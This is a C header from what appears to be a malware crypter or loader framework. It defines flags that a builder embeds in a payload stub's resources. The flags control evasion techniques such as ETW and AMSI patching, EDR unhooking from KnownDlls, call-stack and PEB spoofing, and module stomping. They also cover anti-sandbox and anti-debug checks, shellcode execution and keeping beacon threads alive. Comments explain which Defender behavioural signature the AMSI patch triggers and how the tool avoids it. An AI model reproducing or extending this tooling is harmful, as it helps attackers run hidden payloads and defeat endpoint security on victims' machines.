#ifndef OPSEC_FLAGS_H
#define OPSEC_FLAGS_H

/*
 * OPSEC technique flags embedded in the .rsrc metadata block.
 * Builder sets them based on CLI options; Stub reads them at runtime.
 *
 * OPSEC_FLAG_NO_TLS is a runtime flag read by the Stub after the metadata is
 * parsed; Builder never patches the stub for it.
 */

#define OPSEC_FLAG_NO_ETW           (1u << 0)  /* skip Opsec_PatchEtw()              */
#define OPSEC_FLAG_NO_CALLSTACK     (1u << 1)  /* skip StackSpoof_Init()/Cleanup     */
#define OPSEC_FLAG_NO_PEB           (1u << 2)  /* skip Opsec_SpoofPeb()              */
#define OPSEC_FLAG_NO_TLS           (1u << 3)  /* runtime flag: suppress TLS-debug exit; no stub patch */
#define OPSEC_FLAG_MODULE_OVERLOAD  (1u << 4)  /* use NtCreateSection/NtMapView      */
                                               /* instead of LoadLibraryW stomping   */
#define OPSEC_FLAG_KEEP_ALIVE       (1u << 5)  /* ExitThread(0) instead of           */
                                               /* ExitProcess after RunPE returns —  */
                                               /* keeps beacon threads running        */

/* ── Evasion check disable flags (bits 6–11 and 13–16) ───────────────────────
 *
 * By default ALL evasion checks and the hammering delay are active.
 * Each NO_ flag disables one specific check.  EVASION_FLAG_NO_ALL disables
 * everything in one bit — useful for debugging or clean-room testing.
 *
 * Bit 12 is the opt-in OPSEC_FLAG_UNHOOK, not an evasion disable flag.
 *
 * These bits occupy the same DWORD as the OPSEC flags — no metadata change.
 * Builder encodes them via --disable <token> (see kDisableMap).
 * Stub reads them via opsecFlags from GetPayloadFromResource().
 * --------------------------------------------------------------------------- */
#define EVASION_FLAG_NO_HAMMER       (1u << 6)   /* skip VirtualAlloc/Free hammer    */
#define EVASION_FLAG_NO_DEBUGGER     (1u << 7)   /* skip PEB / NtQIP debugger check  */
#define EVASION_FLAG_NO_API_EMU      (1u << 8)   /* skip RtlComputeCrc32 probe       */
#define EVASION_FLAG_NO_EXEC_CTRL    (1u << 9)   /* skip "wuauctl" semaphore check   */
#define EVASION_FLAG_NO_UPTIME       (1u << 10)  /* skip < 2 min uptime check        */
#define EVASION_FLAG_NO_CPU_COUNT    (1u << 11)  /* skip < 2 CPU check               */
#define OPSEC_FLAG_UNHOOK              (1u << 12)  /* restore ntdll/kernel32/kernelbase .text from \\KnownDlls\\ */
#define EVASION_FLAG_NO_SLEEP_FWD    (1u << 13)  /* skip sleep-forwarding check      */
#define EVASION_FLAG_NO_SCREEN_RES   (1u << 14)  /* skip screen resolution check     */
#define EVASION_FLAG_NO_RECENT_FILES (1u << 15)  /* skip recent-files count check    */
#define EVASION_FLAG_NO_ALL          (1u << 16)  /* disable ALL evasion at once      */

/* ── Payload format flag (bit 17) ──────────────────────────────────────────
 *
 * Set by Builder when the input is raw shellcode, including MZ-prefixed
 * evasive shellcode that fails the PE classification checks.
 * Stub skips RunPE and instead flips the decompressed buffer RW→RX and
 * calls it directly as a void(*)(void) function pointer.
 * -------------------------------------------------------------------------- */
#define PAYLOAD_FLAG_IS_SHELLCODE    (1u << 17)  /* raw PIC shellcode, skip RunPE    */

/* ── Runtime OPSEC flags (bits 18–19) ────────────────────────────────────── */
#define OPSEC_FLAG_NO_AMSI       (1u << 18)  /* skip Opsec_PatchAmsi() — patch is    */
                                             /* applied only when amsi.dll is        */
                                             /* already mapped in the process        */
#define OPSEC_FLAG_NO_BLOCKDLLS  (1u << 19)  /* skip SetProcessMitigationPolicy(     */
                                             /* ProcessSignaturePolicy, MS-signed)   */

/* ── Interactive console (bit 20) ───────────────────────────────────────────
 *
 * RunPE always allocates a console for CUI payloads (their CRT expects one),
 * but keeps it hidden and leaves the std handles inherited from the parent
 * shell untouched.  A visible window alone is not enough for an interactive
 * payload: AllocConsole never replaces handles that are already set, so a
 * payload launched from cmd/PowerShell keeps writing to the parent console and
 * reads its input buffer.  This flag both shows the window and rebinds
 * stdin/stdout/stderr to the new console's device handles.
 *
 * Off by default — a visible console window is a strong behavioural IOC.
 * -------------------------------------------------------------------------- */
#define OPSEC_FLAG_SHOW_CONSOLE  (1u << 20)  /* show CUI console + rebind std handles */

/* ── AMSI patch policy (bit 21) ─────────────────────────────────────────────
 *
 * Patching AmsiScanBuffer on a native payload buys nothing: AMSI only scans
 * .NET / PowerShell / VBScript content, and the write itself is a behavioural
 * signature (Defender: Behavior:Win32/AMSI_Patch_T.B12/B13) that fires on the
 * NtProtectVirtualMemory + write into amsi.dll's .text, regardless of how the
 * syscall is issued.  Builder sets this bit only when the payload actually has
 * a COM descriptor directory (.NET assembly), or when --amsi forces it.
 * -------------------------------------------------------------------------- */
#define PAYLOAD_FLAG_AMSI_PATCH  (1u << 21)  /* patch AmsiScanBuffer at runtime */

/* ── Payload image backing (bit 22) ─────────────────────────────────────────
 *
 * Opt-in via --payload-stomp. Instead of NtAllocateVirtualMemory (MEM_PRIVATE
 * RX image), map a pool DLL with NtCreateSection(SEC_IMAGE) and copy the
 * payload into that view: the payload runs from MEM_IMAGE backed by a system
 * DLL on disk. Falls back to the private mapping when no host fits.
 * -------------------------------------------------------------------------- */
#define OPSEC_FLAG_PAYLOAD_STOMP (1u << 22)  /* run payload from a host DLL image */

/* ── Deep unhook (bit 23) ───────────────────────────────────────────────────
 *
 * Opt-in via --unhook-all (implies --unhook). Restores .text of every mapped
 * module that exists in \KnownDlls\, not just ntdll/kernel32/kernelbase.
 * .rdata/EAT hooks and hardware breakpoints are out of scope.
 * -------------------------------------------------------------------------- */
#define OPSEC_FLAG_UNHOOK_ALL     (1u << 23)  /* restore every KnownDlls module */

#endif /* OPSEC_FLAGS_H */
